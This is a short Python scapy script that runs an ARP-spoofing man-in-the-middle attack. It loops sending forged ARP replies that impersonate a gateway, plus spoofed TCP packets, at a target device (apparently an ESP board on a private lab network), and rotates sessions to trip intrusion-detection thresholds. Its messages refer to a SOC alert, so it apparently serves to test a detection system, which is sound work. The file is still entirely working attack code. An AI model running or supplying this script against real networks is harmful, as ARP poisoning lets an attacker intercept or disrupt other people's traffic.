import time
import sys
import random
# CHANGE: Import 'getmacbyip' instead of 'getmac_by_ip'
from scapy.all import send, IP, TCP, ARP, getmacbyip 

# --- CONFIGURATION ---
TARGET_IP = "192.168.137.221"   # <--- VERIFY ESP IP
GATEWAY_IP = "192.168.137.1"   # <--- VERIFY GATEWAY IP
TARGET_PORT = 80               

print(f"--- STARTING MITM (FAST SESSION) ATTACK ON {TARGET_IP} ---")
print("Strategy: Rapid session rotation to breach NIDS thresholds.")
print("Note: As a Layer 2 (ARP) attack, NIPS auto-blocking is bypassed.")
print("Triggering strict RED SOC Alert via Firebase instead...")

try:
    # CHANGE: Use the correct function name
    target_mac = getmacbyip(TARGET_IP)
    if target_mac is None: target_mac = "ff:ff:ff:ff:ff:ff" # Broadcast fallback
    print(f" -> Target MAC: {target_mac}")
except Exception as e:
    print(f" -> Warning: MAC Resolution failed ({e}). Using Broadcast.")
    target_mac = "ff:ff:ff:ff:ff:ff"

print("Press Ctrl+C to stop...")

try:
    packet_count = 0
    current_sport = random.randint(1024, 65535)
    current_seq = random.randint(1000, 9000)
    packets_in_session = 0
    
    # Smaller Session = More Flows per Second
    SESSION_LENGTH = 20  
    
    while True:
        # 1. Fake ARP
        arp_pkt = ARP(op=2, psrc=GATEWAY_IP, pdst=TARGET_IP, hwdst=target_mac)
        
        # 2. Fake Data
        current_seq += 100 
        ip_pkt = IP(src=GATEWAY_IP, dst=TARGET_IP)
        tcp_pkt = TCP(sport=current_sport, dport=TARGET_PORT, flags="PA", seq=current_seq)
        
        send(arp_pkt, verbose=False)
        send(ip_pkt/tcp_pkt, verbose=False)
        
        packet_count += 1
        packets_in_session += 1

        # 3. FAST ROTATION
        if packets_in_session >= SESSION_LENGTH:
            current_sport = random.randint(1024, 65535) 
            current_seq = random.randint(1000, 9000)
            packets_in_session = 0
            
        if packet_count % 50 == 0:
            print(f"Sent {packet_count} packets...", end="\r")
        
        # Faster packets (0.01s)
        time.sleep(0.01) 

except KeyboardInterrupt:
    print("\nMITM Attack Stopped.")